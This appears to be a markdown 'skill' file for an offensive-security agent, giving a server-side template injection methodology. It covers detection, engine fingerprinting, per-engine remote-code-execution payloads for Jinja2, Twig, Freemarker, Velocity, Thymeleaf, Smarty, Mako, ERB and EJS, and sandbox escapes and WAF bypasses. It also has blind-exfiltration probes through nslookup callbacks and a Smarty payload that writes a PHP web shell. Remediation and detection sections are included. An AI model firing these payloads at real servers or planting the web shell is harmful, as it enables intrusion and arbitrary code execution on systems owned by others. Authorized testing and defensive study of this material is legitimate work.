---
name: godmode-ssti
description: "Server-side template injection for authorized web testing: detect, fingerprint, and exploit SSTI to RCE across Jinja2, Twig, Freemarker, Velocity, Pebble, Smarty, Mako, ERB/Slim, Thymeleaf+SpEL, Handlebars, and Expression Language engines. Covers the polyglot detection funnel, per-engine fingerprinting via differential math/error output, engine-specific RCE primitives, sandbox escapes (Jinja2 attr/str.format, Twig filter/map, Freemarker Execute/ObjectConstructor), blind SSTI via OAST and timing, and the line between CSTI (client) and SSTI (server). Load when a user-controlled value is rendered by a server-side template — name/profile fields, email/PDF/report templates, subject lines, error pages, filename rendering, or any `{{ }}`/`${ }`/`#{ }`/`<%= %>` reflection."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / Template engine"
severity: critical
difficulty: advanced
triggers:
  - "ssti"
  - "server-side template injection"
  - "template injection"
  - "jinja2 rce"
  - "twig rce"
  - "freemarker injection"
  - "thymeleaf spel"
  - "{{7*7}}"
  - "template engine exploit"
  - "sandbox escape template"
tags:
  - injection
  - web
  - rce
  - owasp-top-10
mitre:
  - T1190
  - T1059
cwe:
  - CWE-1336
  - CWE-94
  - CWE-917
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-INPV-18"
capec:
  - CAPEC-242
tools:
  - burp-suite
  - sstimap
  - tinja
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-rce
  - godmode-xss
  - godmode-ssrf
  - godmode-xxe
authorization: required
sources:
  - title: "PortSwigger Research — Server-Side Template Injection (James Kettle)"
    url: "https://portswigger.net/research/server-side-template-injection"
    kind: research
  - title: "PortSwigger Web Security Academy — Server-side template injection"
    url: "https://portswigger.net/web-security/server-side-template-injection"
    kind: docs
  - title: "OWASP WSTG — Testing for Server-Side Template Injection (WSTG-INPV-18)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection"
    kind: standard
  - title: "PayloadsAllTheThings — Server Side Template Injection"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection"
    kind: research
  - title: "NVD — CVE-2025-27516 (Jinja2 attr filter sandbox breakout)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-27516"
    date: "2025-03"
    kind: cve
  - title: "NVD — CVE-2024-56201 (Jinja2 compiler sandbox bypass via filename+content)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-56201"
    date: "2024-12"
    kind: cve
  - title: "A Survey of the Overlooked Dangers of Template Engines (arXiv 2405.01118)"
    url: "https://arxiv.org/html/2405.01118v1"
    date: "2024-05"
    kind: research
  - title: "NVD — CVE-2025-59340 (Jinjava sandbox bypass → arbitrary Java class instantiation)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-59340"
    date: "2025-09"
    kind: cve
  - title: "Reversing CVE-2026-25526: Jinjava ForTag sandbox bypass (class instantiation, file access)"
    url: "https://av4nth1ka.github.io/jinjava-rce-cve-2026-25526"
    date: "2026"
    kind: writeup
  - title: "GitLab Advisory DB — Jinja2 CVE-2025-27516 (attr filter sandbox breakout, fixed 3.1.6)"
    url: "https://advisories.gitlab.com/pkg/pypi/jinja2/CVE-2025-27516/"
    date: "2025-03"
    kind: advisory
  - title: "Snyk — EJS template RCE (prototype-pollution-gated; fixed 3.1.7+/3.1.10+)"
    url: "https://security.snyk.io/package/npm/ejs"
    kind: advisory
  - title: "NVD — CVE-2026-106445 (Handlebars lookupProperty returns Function constructor, < 4.7.10)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2026-106445"
    date: "2026-10-06"
    kind: cve
  - title: "Vladislav Korchagin — Successful Errors: New Code Injection and SSTI Techniques (whitepaper v1.1)"
    url: "https://github.com/vladko312/Research_Successful_Errors"
    date: "2026-02-22"
    kind: research
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2025"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2025"
    date: "2026-02-05"
    kind: research
  - title: "SSTImap (vladko312) — README, version 1.4 engine and technique table"
    url: "https://github.com/vladko312/SSTImap"
    date: "2026-12-31"
    kind: tool
  - title: "TInjA — Template INJection Analyzer (Hackmanit)"
    url: "https://github.com/Hackmanit/TInjA"
    date: "2023-09"
    kind: tool
  - title: "Endor Labs — CVE-2026-40478: a whitespace character broke Thymeleaf's expression sandbox"
    url: "https://www.endorlabs.com/learn/its-about-thyme-how-a-whitespace-character-broke-thymeleafs-expression-sandbox-cve-2026-40478"
    date: "2026-04-15"
    kind: research
  - title: "Borelenzo — From SSTI to SSTI to RCE: bypassing Thymeleaf sandbox <= 3.1.3.RELEASE"
    url: "https://borelenzo.github.io/stuff/2025/04/26/bypassing-thymeleaf-3.1.3-sandbox.html"
    date: "2025-04-26"
    kind: research
  - title: "Thymeleaf release notes (3.0.12: no object creation or static calls in restricted mode)"
    url: "https://thymeleaf.org/releasenotes.html"
    date: "2020-12-21"
    kind: docs
  - title: "stealthcopter — WPML RCE via Twig SSTI (CVE-2024-6386)"
    url: "https://sec.stealthcopter.com/wpml-rce-via-twig-ssti/"
    date: "2024-08-21"
    kind: writeup
  - title: "Intigriti — Exploiting server-side template injection (SSTI)"
    url: "https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-server-side-template-injection-ssti"
    date: "2025-06-15"
    kind: blog
  - title: "Symfony — Twig security release: disallow non-Closures in the sort filter (CVE-2022-23614)"
    url: "https://symfony.com/blog/twig-security-release-disallow-non-closures-in-the-sort-filter"
    date: "2022-02-04"
    kind: advisory
  - title: "FreeMarker 2.3.30 release notes (stricter default member access policy)"
    url: "https://freemarker.apache.org/docs/versions_2_3_30.html"
    date: "2020-03-05"
    kind: docs
---

# Server-Side Template Injection — Offensive Testing Methodology

SSTI happens when user input is concatenated into a template that the server then *evaluates*, rather than passed as data to a pre-compiled template. Because template engines expose language internals (objects, methods, reflection), SSTI usually escalates to **remote code execution**. The engine determines everything: the same `{{7*7}}` that returns `49` in Jinja2/Twig means nothing in Freemarker (`${7*7}`) or ERB (`<%= 7*7 %>`). Detection → fingerprint → engine-specific RCE is the whole game.

> **Authorization:** SSTI is an RCE primitive. Only test inputs in a written, authorized scope; prove execution with benign commands (OAST callback, `id`, a canary file) and gate anything that modifies the host. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find template-rendered inputs:** anything the server echoes after processing — names, bios, email/PDF/report bodies, subject lines, filenames, error messages, admin-editable templates.
2. **Detect** with a math polyglot; separate SSTI (server evaluates) from plain reflection (XSS) and from CSTI (client evaluates).
3. **Fingerprint** the exact engine via differential responses to engine-specific syntax.
4. **Exploit** with that engine's RCE/sandbox-escape primitive.
5. **Blind?** Use OAST (DNS/HTTP callback) or timing to confirm and exfiltrate.
6. **Prove impact safely**, then report engine + sink + fix.

---

## Detection & Triage

### The detection funnel (PortSwigger/Kettle)

Start with a polyglot that errors in a plain-text context but evaluates in a template context:

```text
${{<%[%'"}}%\     -> an error here means your input reaches a parser (template or expression)
```

Then confirm *server-side evaluation* with math that differs between engines:

```text
{{7*7}}        -> 49  => Jinja2, Twig, Nunjucks (Python/PHP/JS)
{{7*'7'}}      -> 7777777 (Jinja2)   vs   49 (Twig, Nunjucks)   # splits Jinja2 from Twig
${7*7}         -> 49  => Freemarker, Velocity (via #set), Thymeleaf, JSP EL, Spring EL
#{7*7}         -> 49  => Ruby (slim/some), JSF EL
<%= 7*7 %>     -> 49  => ERB (Ruby), EJS (Node)
@(7*7)         -> 49  => Razor (.NET)
*{7*7} / ~{}   ->      => Thymeleaf expression types
```

Decision tree:

- `{{7*7}}` → `49` but `${7*7}` → literal → **brace engine** (Jinja2/Twig/Nunjucks). Use `{{7*'7'}}` to split: `7777777` = Jinja2, `49` = Twig or Nunjucks (PortSwigger Academy).
- `${7*7}` → `49` → **Freemarker/Velocity/EL/Thymeleaf**; fingerprint further below.
- `<%= 7*7 %>` → `49` → **ERB/EJS**.
- Math reflects literally everywhere but `<script>`-executes → that's **CSTI/XSS**, not SSTI (`godmode-xss`).
- Nothing reflects but the app sends emails/PDFs/reports → **blind SSTI**; plant a payload and watch for OAST.

### Fingerprint deeper

```text
# Jinja2 vs Twig (both {{ }})
{{7*'7'}}            7777777 => Jinja2    49 => Twig / Nunjucks
{{settings}} / {{config}}            => Jinja2/Flask (dumps config, often secrets)
# Freemarker vs Velocity (both ${ } / #set)
${"freemarker.template.utility.Execute"?new()}   # Freemarker-only class
#set($x=1)$x                                      # Velocity directive
# Smarty (PHP)
{$smarty.version}
# Mako (Python): ${"".__class__}   Elixir EEx: <%= 7*7 %> with Elixir errors
# ERB (Ruby)
<%= 7*7 %>   <%= `id` %>
```

---

## Exploitation (per-engine RCE primitives)

> Prove with a benign command first (`id`, OAST callback). Exact gadget chains shift between language/engine versions — verify against the target's build.

### Jinja2 / Flask (Python)

```python
# recon the object graph
{{ config.items() }}                         # Flask config (SECRET_KEY etc.)
{{ ''.__class__.__mro__[1].__subclasses__() }}  # find a class with os access
# modern reliable RCE gadget (no brittle subclass index)
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
# sandboxed (SandboxedEnvironment)? see CVE-2024-56201 / CVE-2025-27516 below for escapes.
```

### Twig (PHP)

```php
{{7*7}}  -> 49
{{ _self }}  {{ dump(app) }}
# RCE via filter/map (Symfony) or registered functions
{{ ['id']|filter('system') }}
{{ ['id']|map('system')|join }}
# Twig <= 1.19 only (in Twig 2/3 `_self` is no longer the environment):
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
# map/filter/reduce with a callable string: Twig >= 1.41 / 2.10 / 3.0 outside the sandbox.
# Inside the sandbox only Closures are accepted (sort non-Closure bypass = CVE-2022-23614, < 2.14.11 / 3.3.8).
{{_context|keys|join(',')}}                    # enumerate context objects before picking a gadget
# quotes HTML-encoded (WordPress)? build "system"/"id" from dump()|slice(...) pieces joined with ~,
# then run via map (WPML CVE-2024-6386, stealthcopter 2024-08-21)
```

### Freemarker (Java)

```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
# ObjectConstructor / newer builds
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder","id").start()}
```

### Velocity (Java)

```java
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
```

### Thymeleaf + Spring EL (Java)

```java
# expression-injection context (fragment/inline). PRE-3.0.12 builds only:
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
# preprocessing expression (double underscore) is the common injection route in Thymeleaf
```

Since 3.0.12 (2020-12-21) restricted expression mode blocks object creation and static class calls; RESTRICTED mode sets
`restrictVariableAccess`/`restrictExternalAccess` (Endor Labs). On 3.1.x the block list only covered `java.*` (minus `java.time`),
so Spring/Tomcat classes stayed reachable (Borelenzo 2025-04-26). CVE-2026-40478 (<= 3.1.3, fixed 3.1.4): the `new`
pre-check matched only `new` + space, so `new<TAB>` passed. Published canary PoC (literal tab after `new`, writes an
empty file, no command):

```java
[[${new	org.springframework.core.io.FileSystemResource('success.flag').getOutputStream()}]]
```

Follow-ups: CVE-2026-40477 (<= 3.1.3, object scope), CVE-2026-41901 (incomplete fix, < 3.1.5), CVE-2026-136410
(restricted-mode bypass via expression objects, < 3.1.6). Fingerprint the Thymeleaf version before choosing a payload.

### Pebble (Java)

```java
# Pebble < 3.0.9 (PayloadsAllTheThings):
{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}
# newer Pebble: the simple form fails; use the published reflection chain (see arsenal.md)
# CVE-2025-1686 (< 4.1.0): {% include %} path control -> local file read from crafted templates
```

### Smarty (PHP)

```php
{system('id')}
{php}system('id');{/php}        # older Smarty with {php} enabled
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET[0]); ?>",self::clearConfig())}
```

### Mako (Python)

```python
${__import__('os').popen('id').read()}
<% import os %>${os.popen('id').read()}
```

### ERB / Slim (Ruby) & EJS (Node)

```ruby
<%= `id` %>              # ERB
<%= system('id') %>
<%= IO.popen('id').read %>
```
```javascript
<%= global.process.mainModule.require('child_process').execSync('id') %>   // EJS
```

### Handlebars (Node, logic-less — needs a prototype/helper gadget)

```javascript
# Handlebars has no eval; RCE needs a require/constructor gadget via the runtime or a helper.
{{#with "s" as |string|}}{{#with split as |conslist|}} ... {{/with}}{{/with}}
# Treat Handlebars RCE as gadget-dependent; confirm the available helpers/objects first.
# CVE-2026-106445 (3.0.0 to < 4.7.10): lookupProperty returns Function.prototype.constructor before the
# deny list. Needs an attacker-controlled template + allowProtoMethodsByDefault: true + a function in context.
```

---

## Payload Arsenal

Detection funnel, fingerprint probes, per-engine gadget chains (Jinja2, Twig, Freemarker, Velocity, Pebble, Smarty, Mako, ERB/Slim, Thymeleaf+SpEL, Handlebars, Nunjucks, Pug, EJS, Razor, Jinjava, Groovy, Go), sandbox escapes, error/boolean tables and OAST variants are in [arsenal.md](arsenal.md). Gadgets are version-pinned: fingerprint the version first.

```text
Jinja2:       {{ cycler.__init__.__globals__.os.popen('id').read() }}   {{ lipsum.__globals__.os.popen('id').read() }}
Twig >=1.41:  {{ ['id']|map('system')|join }}      {{ ['id']|filter('system') }}   (not in sandbox)
Freemarker:   ${"freemarker.template.utility.Execute"?new()("id")}
Velocity:     #set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
Thymeleaf:    __${T(java.lang.Runtime).getRuntime().exec('id')}__::.x      (pre-3.0.12 only)
Smarty:       {system('id')}                       (v3/v4; deprecated in v5)
Mako:         ${__import__('os').popen('id').read()}
ERB:          <%= `id` %>
EJS:          <%= global.process.mainModule.require('child_process').execSync('id') %>
```

---

## Current Techniques & Recent CVEs

Keep dated and sourced; verify fix versions against vendor release notes before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026-02 | **Error-based and boolean error-based blind SSTI** ("Successful Errors", Korchagin; #1 of PortSwigger Top 10 2025) | Python, PHP, Java, Ruby, NodeJS, Elixir engines | Output is forced into an exception message, or a 1/0 oracle gives one bit per request; implemented in SSTImap 1.3.0+ — whitepaper v1.1 (2026-02-22) |
| 2026-04..11 | **Thymeleaf sandbox series**: CVE-2026-40477/40478 (`new<TAB>`, object scope; <= 3.1.3), CVE-2026-41901 (incomplete fix; < 3.1.5), CVE-2026-136410 (RESTRICTED bypass via expression objects; < 3.1.6) | thymeleaf, -spring5, -spring6 | Preprocessing, `th:utext`, `th:on*`, fragment names — NVD, Endor Labs, Borelenzo |
| 2026-10 | **CVE-2026-106445** Handlebars `lookupProperty` returns the Function constructor | handlebars 3.0.0 to < 4.7.10 | Needs attacker template + `allowProtoMethodsByDefault` + a function in context — NVD |
| 2026-05 | **CVE-2026-9558** Mautic theme Twig rendered without sandbox | Mautic 1.3.0 to < 4.4.20, 5.x < 5.2.11, 6.x < 6.0.9, 7.x < 7.1.2 | Theme upload permission → code execution — NVD |
| 2026-02 | **CVE-2026-25526** Jinjava ForTag sandbox bypass | Jinjava < 2.7.6 and 2.8.0 to < 2.8.3 | Arbitrary Java class instantiation and file access — NVD |
| 2025-12 | **CVE-2025-66294** Grav Twig SSTI | Grav < 1.8.0-beta.27 | Weak `cleanDangerousTwig` regex; editor → command execution, sometimes unauthenticated — NVD |
| 2025-09 | **CVE-2025-59340** Jinjava | < 2.8.1 | `constructFromCanonical()` lets Jackson deserialize into arbitrary classes (e.g. `java.net.URL` read) — NVD |
| 2025-02 | **CVE-2025-1686** Pebble `include` path control → local file read | Pebble < 4.1.0 | NVD |
| 2024-12..2025-03 | **Jinja2 sandbox escapes**: CVE-2024-56201 (filename+content), CVE-2024-56326 (stored `str.format` ref), CVE-2025-27516 (`|attr` → `str.format`) | Jinja < 3.1.5 / < 3.1.6 | NVD |
| 2024-09..11 | **Twig sandbox**: CVE-2024-45411 (checks skipped; < 1.44.8/2.16.1/3.14.0), CVE-2024-51754/51755 (`__toString()` in arrays, ArrayAccess; < 3.11.2, 3.12 to < 3.14.1) | Twig | NVD |
| 2024-08 | **CVE-2024-6386** WPML Twig SSTI, Contributor → RCE (quote-less string building) | WPML <= 4.6.12 | stealthcopter 2024-08-21 |
| 2024-04 / 2025-03 | **Jinja2 SSTI in products**: CVE-2024-32651 changedetection.io (<= 0.45.20), CVE-2025-1040 AutoGPT (<= 0.3.4) | Python apps | NVD |
| 2024-04 | **CVE-2024-33883** EJS missing pollution protection | ejs < 3.1.10 | Prototype-pollution-gated `options` reach `compile` — NVD, Snyk |
| 2024-01 | **CVE-2023-22527** Confluence unauthenticated template injection (Velocity → OGNL) | Confluence DC/Server 8.0.x to 8.5.3 | CISA KEV; reference case for SSTI in a product — NVD |
| 2022-02 | **CVE-2022-23614** Twig sandbox `sort` accepts non-Closure callables | Twig 2.x < 2.14.11, 3.x < 3.3.8 | Used by SSTImap's error/boolean Twig payloads — Symfony advisory |
| ongoing | **Blind SSTI in email/PDF/report generators** | async renderers | OAST, unique subdomain per field — PortSwigger |

All rows were checked against the CVE records (cvelistV5/NVD) on 2026-12-31. CVE-2024-21624, once listed here as an OpenMetadata Freemarker RCE, is a nonebot2 `MessageTemplate` information leak and was removed. The Jinja2, Twig, Thymeleaf and Jinjava series confirm the rule: **sandboxes get escaped — keep them patched and treat them as defense-in-depth, not a guarantee.**

---

## Error-based & boolean blind SSTI (2025-2026)

When output is not reflected but the app shows verbose errors, push the result into an exception message
(error-based). When it only shows "error page vs normal page", divide by a condition (boolean error-based blind): one
request per bit, faster and less noisy than `sleep`. Source: Korchagin, Successful Errors (payload tables in the repo).

```text
# engine-agnostic probes (wrap in each delimiter: {{ }} ${ } #{ } <%= %> { } *{ } @( ) )
(1/0).zxy.zxy                     # verbose error names the language/engine
(3*4/2)          vs  3*)2(/4        # boolean pair 1: ok vs syntax error
((7*8)/(2*4))    vs  7)(*)8)(2/(*4  # boolean pair 2: need both pairs to agree before claiming SSTI
```

| Language | Error-based sink (OUTPUT lands in the message) | Boolean oracle |
|---|---|---|
| Python / Jinja2 | `getattr("", "x" + OUTPUT)`; Jinja2: `cycler.__init__.__globals__.__builtins__.getattr(...)` | `1 / (COND)` |
| PHP / Twig | `call_user_func(OUTPUT)`, `fopen(OUTPUT, "r")`; Twig: `{%include ["Y:/A:/", OUTPUT]|join%}` | `1 / (COND)` |
| Java SpEL / EL | `T(java.lang.Integer).valueOf(OUTPUT)` | `1/((COND)?1:0)+""` |
| Freemarker | `${("xx"+OUTPUT)?new()}` | `${1/((COND)?string('1','0')?eval)}` |
| Velocity | `#include(OUTPUT)` | `#if(COND)#include("Y:/A:/xxx")#end` |
| Ruby | `File.read(OUTPUT)` | division by zero when COND is false |
| NodeJS | `require(OUTPUT)`, `""["x"][OUTPUT]` | `[""][0 + !(COND)]["length"]` |
| Elixir EEx | `[1, 2][OUTPUT]` | `1/((COND)&&1\|\|0)` |

Example: Freemarker error-based `${("xx"+("freemarker.template.utility.Execute"?new()("id")))?new()}`. Full per-engine tables are in [arsenal.md](arsenal.md) section 17. SSTImap 1.3.0+ runs these as techniques E and B.

---

## Blind SSTI (OAST & timing)

```text
Jinja2:     {{ cycler.__init__.__globals__.os.popen('nslookup <engine>-<field>.<id>.oast.site').read() }}
Freemarker: ${"freemarker.template.utility.Execute"?new()("nslookup <engine>-<field>.<id>.oast.site")}
timing:     {{ cycler.__init__.__globals__.os.popen('sleep 10').read() }}   # last resort; prefer the boolean oracle
```

Encode engine and field in the OAST subdomain so a callback that arrives hours later from a queued email/PDF worker identifies its source.

---

## Bypass Playbook

Full ladders (keyword/char filters, sandbox escapes, WAF evasion) are in [bypasses.md](bypasses.md); cross-surface WAF evasion is in `godmode-waf-bypass`.

| Defense in place | Bypass class |
|---|---|
| keyword block (`os`,`system`,`popen`,`class`) | string concat (`'po'~'pen'`), attribute/item access, `|attr`, reflection by name |
| char block (dots / quotes / underscores) | hex-escaped dunders `\x5f\x5f`, item access `['...']`, `request`/`cycler` indirection |
| direct-call filter (Twig `system` blocked) | `|filter('system')`, `|map('system')`; `registerUndefinedFilterCallback` on Twig <= 1.19 |
| **engine sandbox** (Jinja2, Twig, Thymeleaf RESTRICTED, Jinjava, Freemarker resolver) | version CVEs in the table above; Twig `sort` non-Closure (CVE-2022-23614); Thymeleaf non-`java.*` classes |
| no reflection, verbose errors | error-based extraction; boolean 1/0 oracle |
| WAF signature on `{{`/`${`/`<%` | encoding, alternate delimiters, whitespace, split across params |

---

## Proving Impact (Safe PoC)

- Confirm with **`id`/`whoami`/`hostname`** or a **DNS callback** — not a destructive command.
- For data exposure, read a **non-sensitive** config value (`{{config}}` can leak `SECRET_KEY` — redact it in the report; proving you can read config is enough).
- Write a timestamped **canary file** (`/tmp/gm-<id>.txt`) rather than modifying app data to demonstrate write/exec.
- Capture the request, the engine fingerprint, the command output, and the execution context (OS user). Note that SSTI = full RCE for severity.

## Detection / Defender View

- **In logs:** template metacharacters in user fields (`{{`, `}}`, `${`, `<%`, `#{`, `?new()`, `__class__`, `__globals__`, `T(java...)`); errors referencing the template engine (`jinja2.exceptions`, `freemarker.core`, `Twig\Error`) surfacing from user input; child processes (`sh -c id`) spawned by the web app; outbound DNS/HTTP from the app host (blind SSTI exfil).
- **Signatures/queries:** EDR for the web/app process spawning shells; WAF rules for template-engine syntax and reflection gadgets; alert on `SECRET_KEY`/config access patterns; bursts of template-engine exceptions (`ZeroDivisionError`, `ArithmeticException`, `Y:/A:/` include paths) from one client = error/boolean SSTI probing.
- **Hunt:** app rendering user-supplied strings as templates (code review / dynamic template names); email/report workers executing OS commands; unexpected `popen`/`ProcessBuilder`/`Runtime.exec` call sites fed by request data.

## Remediation

- **Never build templates from user input.** Pass user data as **context variables** to a pre-compiled, static template; do not use user input as the template string or the template *name/path*.
- If users must supply templates, use a **logic-less engine** (Mustache/plain Handlebars without dangerous helpers) and render in a **locked-down sandbox** — but treat sandboxes as defense-in-depth, not a guarantee (see the Jinja2 CVEs: sandboxes get escaped; keep them patched).
- **Disable dangerous features:** Smarty `{php}`, Freemarker `Execute`/`ObjectConstructor`/`new` built-ins (set `RESOLVER`/`TemplateClassResolver` to deny unsafe classes), Velocity introspection; Thymeleaf — avoid user-controlled expression fragments and preprocessing.
- **Least privilege and patching:** render in a low-priv worker with no egress; patch engines (Jinja 3.1.6+, Twig 3.14.1+, Thymeleaf 3.1.6+, Jinjava 2.8.3+, handlebars 4.7.10+) and hide verbose template errors in production, which also removes the error-based channel.

## Engagement Cheatsheet

```bash
# 1. detect
${{<%[%'"}}%\      then   {{7*7}}  ${7*7}  <%= 7*7 %>
# 2. split brace engines
{{7*'7'}}   -> 7777777 Jinja2 | 49 Twig/Nunjucks
(1/0).zxy.zxy   # verbose error names the language (ZeroDivisionError = Python, ArithmeticException = Java)
# 3. RCE
Jinja2:    {{ cycler.__init__.__globals__.os.popen('id').read() }}
Freemarker:${"freemarker.template.utility.Execute"?new()("id")}
Twig:      {{ ['id']|map('system')|join }}
ERB:       <%= `id` %>
# 4. blind
{{ cycler.__init__.__globals__.os.popen('nslookup <id>.oast.site').read() }}
# 5. automate
python3 sstimap.py -u 'https://target/?name=John'     # SSTImap 1.4: rendered, error, boolean, time techniques
tinja url -u 'https://target/?name=John' --csti      # TInjA polyglot fingerprinting (44 engines), CSTI too
# tplmap is legacy (Python 2 era, unmaintained); use SSTImap
# 6. prove with id/callback/canary, report engine + sink + fix
```

## Pitfalls & OPSEC

- `{{7*7}}=49` can also be **CSTI** (Angular/Vue) — confirm it evaluates *server-side* (e.g. in a response rendered without JS, or in an email/PDF) before claiming SSTI.
- Subclass-index gadgets (`__subclasses__()[132]`) are **build-specific and fragile** — prefer stable gadgets (`cycler`/`lipsum`/`request.application`).
- Sandboxed environments block many gadgets; don't declare "not exploitable" without trying known escapes and the recent CVEs.
- RCE payloads spawn processes and hit EDR — keep PoCs to `id`/callbacks; avoid reverse shells unless the ROE allows.
- Blind SSTI can fire **minutes/hours later** in a back-end worker — use unique OAST subdomains and be patient.
- Error-based leakage of `SECRET_KEY`/config is itself high-impact even without full RCE — capture it (redacted).
- `{{7*'7'}}`: `7777777` = Jinja2, `49` = Twig/Nunjucks. Do not invert it in the report.
- Gadget age: Twig `_self.env` (<= 1.19), Thymeleaf `T()` (< 3.0.12), Freemarker `?api`/classloader recon (< 2.3.30), Pebble `getClass()` (< 3.0.9) are old-version payloads. A failure on a modern build is not proof of safety; try the error/boolean techniques and the version's CVEs.
- A verbose error page with no reflection is not "info disclosure only": try error-based extraction first.

## Key References

- CWE-1336 (SSTI), CWE-94 (code injection), CWE-917 (EL injection); OWASP A03:2021 / A05:2025; WSTG-INPV-18; CAPEC-242; ATT&CK T1190, T1059.
- PortSwigger Research — Server-Side Template Injection (James Kettle) — https://portswigger.net/research/server-side-template-injection
- PortSwigger Academy — SSTI — https://portswigger.net/web-security/server-side-template-injection
- OWASP WSTG — Testing for SSTI — https://owasp.org
- PayloadsAllTheThings — SSTI — https://github.com/swisskyrepo/PayloadsAllTheThings
- Korchagin — Successful Errors (2026-02-22) — https://github.com/vladko312/Research_Successful_Errors
- PortSwigger — Top 10 web hacking techniques of 2025 (2026-02-05) — https://portswigger.net/research/top-10-web-hacking-techniques-of-2025
- SSTImap — https://github.com/vladko312/SSTImap ; TInjA — https://github.com/Hackmanit/TInjA
- Endor Labs — CVE-2026-40478 (2026-04-15) — https://www.endorlabs.com/learn/its-about-thyme-how-a-whitespace-character-broke-thymeleafs-expression-sandbox-cve-2026-40478
- Borelenzo — Thymeleaf <= 3.1.3 sandbox bypass (2025-04-26) — https://borelenzo.github.io/stuff/2025/04/26/bypassing-thymeleaf-3.1.3-sandbox.html
- Thymeleaf release notes — https://thymeleaf.org/releasenotes.html ; FreeMarker 2.3.30 notes — https://freemarker.apache.org/docs/versions_2_3_30.html
- stealthcopter — WPML Twig SSTI (2024-08-21) — https://sec.stealthcopter.com/wpml-rce-via-twig-ssti/ ; Intigriti SSTI guide (2025-06-15) — https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-server-side-template-injection-ssti
- Symfony — CVE-2022-23614 (2022-02-04) — https://symfony.com/blog/twig-security-release-disallow-non-closures-in-the-sort-filter
- CVEs (NVD): CVE-2025-27516, CVE-2024-56201, CVE-2024-56326 (Jinja2); CVE-2024-45411, CVE-2024-51754, CVE-2024-51755 (Twig); CVE-2026-40477, CVE-2026-40478, CVE-2026-41901, CVE-2026-136410 (Thymeleaf); CVE-2025-59340, CVE-2026-25526 (Jinjava); CVE-2026-106445 (Handlebars); CVE-2025-1686 (Pebble); CVE-2025-66294 (Grav); CVE-2026-9558 (Mautic); CVE-2024-6386 (WPML); CVE-2023-22527 (Confluence)
- EJS (Snyk) — https://security.snyk.io/package/npm/ejs
- arXiv 2405.01118 — template-engine danger survey — https://arxiv.org/html/2405.01118v1
- Companion files in this skill folder: `arsenal.md` (full per-engine RCE gadgets + sandbox escapes), `bypasses.md` (full filter/sandbox/WAF bypasses)
